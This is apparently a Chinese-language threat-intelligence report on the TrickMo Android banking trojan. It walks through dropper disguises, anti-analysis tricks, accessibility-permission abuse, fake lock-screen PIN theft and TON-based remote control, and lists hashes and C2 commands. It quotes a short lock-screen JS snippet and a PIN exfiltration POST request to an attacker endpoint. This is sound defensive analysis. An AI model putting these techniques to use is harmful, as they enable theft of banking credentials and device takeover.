# [事件] TrickMo全屏仿冒系统锁屏窃PIN与TON网络远控银行木马

* **攻击类型**：密码框诱导 / Android 设备端接管（DTO）银行木马（假流媒体与 Chrome 释放器投毒、畸形 ZIP 与 JSONPacker 反分析、伪造 Google Services 强迫开启无障碍与 `clicker.json` 自动授权、HTML 网银覆盖层与全屏高仿系统锁屏窃取 PIN/图案、TON `.adnl` 匿名 C2 与 SSH/SOCKS5 代理跳板盗刷）
* **活跃时间与地区**：2019年由 CERT-Bund 首次识别（源自 TrickBot 团伙）；2024年6月–10月 Cleafy 与 Zimperium 追踪到携带畸形 ZIP、JSONPacker 及假锁屏模块的活跃变种（发现 **40 个**变种、**16 个** Dropper 与 **22 个**活跃 C2；暴露 C2 内留存 **12 GB** 窃密数据及约 **13,000 个**唯一受害者 IP，主要集中在**加拿大、阿联酋、土耳其、德国**，并针对德语/英语地区）；2024年12月起观测到运行时下发 `dex.module`；2026年1月–5月 ThreatFabric 披露迁移至 TON 网络的 Variant C，通过 Facebook 广告定向攻击**法国、意大利、奥地利**银行与钱包用户
* **涉事软件与样本**：
  * **恶意家族**：`TrickMo`（及 2026 Variant C）
  * **Dropper 伪装应用与哈希**：
    * `TikTokApp18+`（`com.app16330.core20461`，SHA-256 `01889a9ec2abecb73e5e8792be68a4e3bc7dcbe1c3f19ac06763682d63aa8c21`；`com.app15318.core1173`，SHA-256 `177ef86c57c31b29850227dbc8288b735bea977587f2f0a49cfc4089a644a2c4`）
    * `Live Streaming`、`Google Chrome`（内嵌 `assets/base.apk`）
  * **主体宿主应用与动态载荷**：
    * `Google Play Services` / `Google Services`（`uncle.collop416.wifekin78`，SHA-256 `e2e218ddf698b4c0099fd2a9619d6912a71f75beb51669a4e3ae4fc71f745d03`；`nibong.lida531.butler836`，SHA-256 `749bbcbc3e5d2d524344d52b6471dfa7b8d3ecdeb0b11ab82c843d497a056c8f`；`dreammes.ross431.in`）
    * 运行时加载 APK `dex.module`（旧版 SHA-256 `143c0e12d2aa1bdecde59f273139dd5605d00f61cda7f626224e07390119c026`；2026 新版 SHA-256 `4cd8635062ff6b0885216a0b1658ebcb2938b670f7ac08ecb0b5fb85d8973ea0`）
  * **涉案目标与基础设施**：ATB Mobile、Alpha Bank、Binance、多国银行/金融科技/加密钱包/身份认证器及企业 VPN；外传端点 `android.ipgeo.at`（`POST /accs_data/pin/save.php`）；2026 Variant C 采用 TON `.adnl` 伪域名与本地 TON 代理
  * **高危权限与系统能力**：`BIND_ACCESSIBILITY_SERVICE`、`BIND_DEVICE_ADMIN`、`SYSTEM_ALERT_WINDOW`、默认短信应用接管、`BIND_NOTIFICATION_LISTENER_SERVICE`、`MediaProjection` 录屏与虚拟显示、NFC 权限声明（2026 版预留未使用）
  * **本地已核验在野实样**：
    * `TrickMo`（`Google services` / `nilheart.ptur744.lens` / 2025）：SHA-256 `ceea4208d55b4de89279633183dae164e57aa03d729ade7d39a75c7d1e583078` ｜ 本地路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/TrickMo_ceea4208d55b4de8.apk`
    * `TrickMo`（`Google Play Services` / `monger.discard.wheneer52` / 2025）：SHA-256 `04cb1225b4a5a0c256234a9b027408994c45911041766fe0b7e691c44a29389d` ｜ 本地路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/TrickMo_04cb1225b4a5a0c2.apk`
    * 同序列关联参考实样 `DoubleLocker`（`owd.qusutsqfdo.mbpepvxhxly`）：SHA-256 `79e602a062d05fbb1409afc16e6d41ac0645576b2b5c1899dc93e6852c30a71f` ｜ 本地路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/DoubleLocker_79e602a062d05fbb.apk`
    * 同序列关联参考实样 `SpyAgent`（`yps.eton.application`）：SHA-256 `59aa5297b983f2709a113eab96d1b1e18aa04029b1089ba0b3f23ed68f6659ab` ｜ 本地路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/SpyAgent_59aa5297b983f270.apk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：社交广告引流与反分析 Dropper 侧载投放

* **行为序列与强迫交互**：
  1. 攻击者通过 Facebook 广告等渠道开展定向投放（远控遥测标签包含 `Tic_Italy_FB`、`Tic_France_FB`、`Tic_AT`、`LS`、`tiktok`），将第一阶段 Dropper 伪装为 `TikTokApp18+`、`Live Streaming` 或 `Google Chrome` 浏览器。
  2. Dropper 仅实现极简“应用更新”功能并请求极少权限以降低查杀特征；同时采用**畸形 ZIP（Malformed ZIP）**（构造与 `AndroidManifest.xml`、`classes.dex` 同名的目录以破坏常规解压与 JADX 分析）和 **JSONPacker** 对载荷进行保护。
  3. 受害者安装后，伪装为 Chrome 的 Dropper 弹出警告提示需要更新 Google Play Services；用户确认更新后，Dropper 释放并诱导安装内置资源 `assets/base.apk`（即伪装为 `Google Services` / `Google Play Services` 的 TrickMo 主体）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Cleafy Labs 报告）】**
> * 伪装成 `Google Chrome` 浏览器的 Dropper 在安装启动后弹出警告消息，提示用户必须更新 `Google Play services` 方可继续，诱导用户确认安装内嵌的第二个 APK。

![阶段 1 实景（本机实拍）：TrickMo 关联样本（ceea4208d55b）以 Google services 名称混入应用抽屉并跳转隐藏空 Activity 触发载荷](../../assets/samples/android/ceea4208d55b_utg_storyboard.png)

![阶段 1 实景（本机实拍）：同序列关联参考实样 DoubleLocker 伪装 Adobe Flash Player 请求通话、联系人与媒体文件权限](../../assets/samples/android/79e602a062d0_emu_step1.png)

#### 阶段 2：伪装系统服务强迫开启无障碍与 `clicker.json` 自动扩权

* **行为序列与强迫交互**：
  1. 释放安装的主体应用以 `"Google Services"` 或 `"Google Play Services"` 身份运行（本地实样 `04cb1225`、`ceea4208` 显式将服务名伪装为官方名称并内嵌 `assets/www/index.html` 与 `assets/www/inject.js`）。
  2. 应用启动后弹出引导窗口，指示受害者前往 `"Settings"` -> `"Downloaded Services"` 为 `"Google Services"` 开启无障碍服务；本地实样还利用“优化隐私/省电”或“杀毒软件会误报、必须开启否则无法运行”等话术消解用户戒心，并伪造 `isAccessibilityTool="true"` 以绕过 Android 14+ 的高危权限限制。
  3. 一旦获取无障碍权限，木马加载内置或从 C2 `/config` 下载的 `clicker.json` 规则配置，驱动 `Clicker` 类自动模拟点击系统授权弹窗：自行授予设备管理器权限、悬浮窗权限（`RequestOverlayPermission`）、忽略电池优化（`RequestIgnoreBatteryOptimizations`），并将自身设为默认短信应用（`SetSmsApp`）以静默拦截和隐藏一次性验证码（OTP）。
  4. 借 `clicker.json` 预设的多语言界面文本过滤规则，木马还会自动阻止系统更新（如 Samsung Update）、关闭安全功能与 Google Play Protect，并在用户打开应用信息尝试卸载时阻断操作。
* **真实诱骗原话 / 界面文案**：

> **【系统设置引导路径与自动化劫持关键词（Cleafy Labs 报告）】**
> * 无障碍引导目标路径关键词：`"Settings"`（“设置”）→ `"Downloaded Services"`（“已下载的服务”）→ `"Google Services"`
> * `clicker.json` 自动化点击匹配的界面文本关键词：德语 `"Aktivieren"`（“激活”）、`"App-info"`（“应用信息”）、`"Deinstall"`（“卸载”）；英语 `"Activate"`（“激活”）、`"App info"`（“应用信息”）、`"Uninstall"`（“卸载”）
>
> **【原文转述话术（本地已核验实样 `ceea4208` / `04cb1225`）】**
> * 引导页面向用户宣称必须开启 `"Google services"` / `"Google Play Services"` 无障碍服务方能正常运行（并谎称安全软件告警属于误报，或以优化隐私、同步个人数据与省电作为开启理由）。

![阶段 2 实景（本机实拍）：TrickMo 实样（04cb1225b4a5）伪装 Google Play Services 从应用抽屉搜索启动并切入隐藏白屏 Activity](../../assets/samples/android/04cb1225b4a5_utg_storyboard.png)

#### 阶段 3：网银 HTML 覆盖层、高仿安卓系统锁屏窃 PIN 与录屏窃密

* **行为序列与强迫交互**：
  1. 木马通过 HTTP POST `/c` 端点向 C2 上报设备手机号、机型及全量已装应用列表（`getInstalledApps`）；C2 据此下发 `SaveHtml` 指令及目标银行包名与钓鱼 HTML URL（覆盖 ATB Mobile、Alpha Bank、Binance 等银行、加密平台、身份认证器及企业 VPN/内网服务）。
  2. 当目标应用切入前台时，木马弹出全屏 WebView HTML 钓鱼覆盖层窃取账户名与密码，并由无障碍键记（支持按包名配置白/黑名单 `setKeyLoggerConfig`）、屏幕录制（`ScreenRecord` / `startRecord`）及剪贴板采集同步收割输入内容。
  3. **高仿系统锁屏窃 PIN/图案（Zimperium 披露）**：部分变种通过全屏 WebView 加载外部托管的 HTML 页面，高仿设备真实的 **Android 解锁图案或数字 PIN 锁屏界面**；用户误以为锁屏验证而输入 PIN 或图案后，页面 JS 调用 WebView 绑定的 `Android.getAndroidId()` 接口获取设备唯一标识，连同 PIN/图案一并 POST 提交至 C2 服务器 PHP 脚本（如 `android.ipgeo.at/accs_data/pin/save.php`），使攻击者在锁屏状态下仍可远程解锁设备。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Zimperium 报告）】**
> * 全屏外部 HTML 页面直接模拟 Android 设备真实锁屏界面（锁屏图案与 PIN 码输入界面），诱骗受害者输入真实解锁凭据；原始报告以截图展示界面形态，未附加额外弹窗诱导文本。

![阶段 3 实景（报告原图）：Zimperium 披露的锁屏窃密页面 JS 获取 Android ID 与 POST 回传 PIN 码的抓包截图](../../assets/report_screenshots/p2_cred/zimperium-com-6a0f041795_24e8154c.png)

#### 阶段 4：隐藏图标防卸载、TON `.adnl` 匿名远控与 SSH/SOCKS5 代理端侧欺诈

* **行为序列与强迫交互**：
  1. **防发现与防卸载**：木马隐藏桌面图标（`ChangeIcon`）并禁止通知提醒（`DisableNotifications` / `setNotificationFilter`），当用户试图进入应用管理或卸载时，借助无障碍事件与弹窗阻断退出或点击取消。
  2. **2026 Variant C 架构升级（TON `.adnl` + 动态 `dex.module`）**：2026 年变种将核心攻击逻辑封装在运行时按地域过滤下发的 `dex.module` APK 中，宿主内嵌本地 TON 代理并绑定 HTTP 客户端，使全部 C2 流量经由 The Open Network（TON）的 `.adnl` 伪顶级域名路由（少量明网域名走公共 DoH），规避传统域名查封与边界流量特征识别。
  3. **网络侦察、SSH 隧道与设备端 SOCKS5 代理跳板**：新版 `dex.module` 除提供基于 `socket.io` 与 VNC 的实时交互控屏（`startVnc` / `startScreenshotStreaming` / `configureScreenBrightness`）外，新增 5 项网络侦察原语（`curl`、`dnsLookup`、`ping`、`telnet`、`traceroute`）、双向 SSH 端口转发隧道（`startLocalTunnel` / `startTunnel`）及带用户名密码认证的设备端 SOCKS5 代理（`startSocks5Proxy`）。攻击者将 SOCKS5 代理通过 SSH 远程转发隧道暴露出来，使欺诈流量直接以受害者手机真实 IP 出口发起，绕过银行、电商和加密交易所的 IP 风控，并在夜间远程解锁手机完成端侧欺诈转账（DTO）。
  4. **关联 C2 运维失误数据泄露（Cleafy 披露）**：2024 年旧版 C2 服务器存在未鉴权目录暴露，导致超过 **12 GB** 受害者数据（含登录凭据 CSV、操作日志、银行卡与护照证件照 ZIP 压缩包）暴露于公网，引发二次勒索与身份盗窃风险。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段施害方前端文字话术（主要在后台、黑屏/调暗亮度或锁屏后静默执行远控与代理转发）。

---

### 真实样本静态逆向与代码对抗特征

* **反分析与脱壳机制（Cleafy Labs & ThreatFabric）**：
  * **畸形 ZIP**：在 APK 压缩包内写入与 `AndroidManifest.xml`、`classes.dex` 同名的目录，破坏常规解包流程与 JADX 等反编译工具，需用 `apktool` 等工具提取 Manifest。
  * **JSONPacker 运行时解密**：2024 年样本（如 `dreammes.ross431.in`）通过 `com.turkey.inner.Uactortrust` 类从 `/data/user/0/dreammes.ross431.in/app_inflict/wF.json` 解密加载恶意 DEX。
  * **动态模块化与预留能力（2026 Variant C）**：宿主仅作持久化启动器，运行时拉取 `dex.module`（基于 `socket.io` 通信）；旧版曾使用 Pine Hook 框架拦截 HTTP 与 Firebase Cloud Messaging 调用，2026 Variant C 中 Pine 框架虽仍初始化但暂未挂载 Hook，且 Manifest 声明全套 NFC 权限并上报 NFC/HCE 特征位以备后续热推送载荷。
* **锁屏窃密与 JS 桥接代码（Zimperium 图 3 提取）**：
  ```javascript
  <script type="text/javascript">
    var androidId;
    if (typeof Android !== 'undefined') {
      androidId = Android.getAndroidId();
    } else {
      androidId = "test";
    }
  </script>
  ```
  * 上报请求：`POST /accs_data/pin/save.php HTTP/1.1` → `Host: android.ipgeo.at`，请求体：`my_id=2f0bac4f928877b9&pin=715896`。
* **本地已核验在野实样静态特征**：
  * `ceea4208d55b4de8...`（`nilheart.ptur744.lens` / `Google services` / `10,414,176` 字节）：全空字段 X.509 签名证书，单 `classes.dex` + 四架构 `libtool-checker.so`，内置 `assets/www/index.html` 与口令加密的 `assets/www/inject.js` 网页注入载荷。
  * `04cb1225b4a5a0c2...`（`monger.discard.wheneer52` / `Google Play Services` / `7,470,044` 字节）：Manifest 实测声明 **21 项权限**（含 `BIND_ACCESSIBILITY_SERVICE`、`BIND_NOTIFICATION_LISTENER_SERVICE`、`BROADCAST_SMS`、`DUMP` 等），证书主体荒诞拼凑多国地名（`CN=Prague Corp 1582, O=Oppo, L=New York, ST=FL, C=FR`），内置 `assets/www/index.html` 与 `inject.js`，UI 字符串命中 `cvv` / `webview`。
* **C2 指令集与功能分类（Cleafy & ThreatFabric 汇总）**：
  * 设备与权限操控：`OpenAccessibilitySettings`、`openAppSettings`、`openNotificationSettings`、`openSetNewPasswordSettings` / `OpenSetNewPasswordSettings`、`RequestOverlayPermission`、`RequestIgnoreBatteryOptimizations`、`SetSmsApp`、`DisableNotifications` / `setNotificationFilter`、`ChangeIcon`、`UnlockScreen`、`ShowCover`、`configureScreenBrightness`。
  * 窃密与媒体采集：`SaveHtml`、`setKeyLoggerConfig`、`startRecord` / `ScreenRecord`、`getScreenshot` / `TakeScreenshot`、`startScreenshotStreaming`、`GetAllPhotos`、`GetAllVideos`、`uploadArchive`、`ReadSms`、`ReadCalls`、`getUsageStats`。
  * 远控与网络跳板（2026 Variant C 新增）：`startVnc` / `stopVnc`、`startLocalTunnel`、`startTunnel` / `stopTunnel`、`startSocks5Proxy` / `stopSocks5Proxy`、`curl`、`dnsLookup`、`ping`、`telnet`、`traceroute`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ThreatFabric: New TrickMo Variant — Device Take Over Targeting Banking, Fintech, Wallet & Auth Apps](https://www.threatfabric.com/blogs/new-trickmo-variant-device-take-over-malware-targeting-banking-fintech-wallet-auth-app)
  * [Cleafy Labs: A New TrickMo Saga — From Banking Trojan to Victim's Data Leak](https://www.cleafy.com/cleafy-labs/a-new-trickmo-saga-from-banking-trojan-to-victims-data-leak)
  * [Zimperium: Expanding the Investigation — Deep Dive into Latest TrickMo Samples](https://zimperium.com/blog/expanding-the-investigation-deep-dive-into-latest-trickmo-samples)
* **真实下载样本**：
  * `TrickMo`（`nilheart.ptur744.lens` / `Google services`）：SHA-256: `ceea4208d55b4de89279633183dae164e57aa03d729ade7d39a75c7d1e583078` ｜ 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/TrickMo_ceea4208d55b4de8.apk`
  * `TrickMo`（`monger.discard.wheneer52` / `Google Play Services`）：SHA-256: `04cb1225b4a5a0c256234a9b027408994c45911041766fe0b7e691c44a29389d` ｜ 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/TrickMo_04cb1225b4a5a0c2.apk`
  * `DoubleLocker`（`owd.qusutsqfdo.mbpepvxhxly`，同序列关联参考实样）：SHA-256: `79e602a062d05fbb1409afc16e6d41ac0645576b2b5c1899dc93e6852c30a71f` ｜ 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/DoubleLocker_79e602a062d05fbb.apk`
  * `SpyAgent`（`yps.eton.application`，同序列关联参考实样）：SHA-256: `59aa5297b983f2709a113eab96d1b1e18aa04029b1089ba0b3f23ed68f6659ab` ｜ 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/SpyAgent_59aa5297b983f270.apk`
* `TrickMo`（`orkei.ti981.pay` / `Google services`）：SHA-256: `b80c00bc987ea9acacec57eeaf299421da8e083f611084816bf0c015c7088ded` ｜ 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/TrickMo_b80c00bc98.apk`
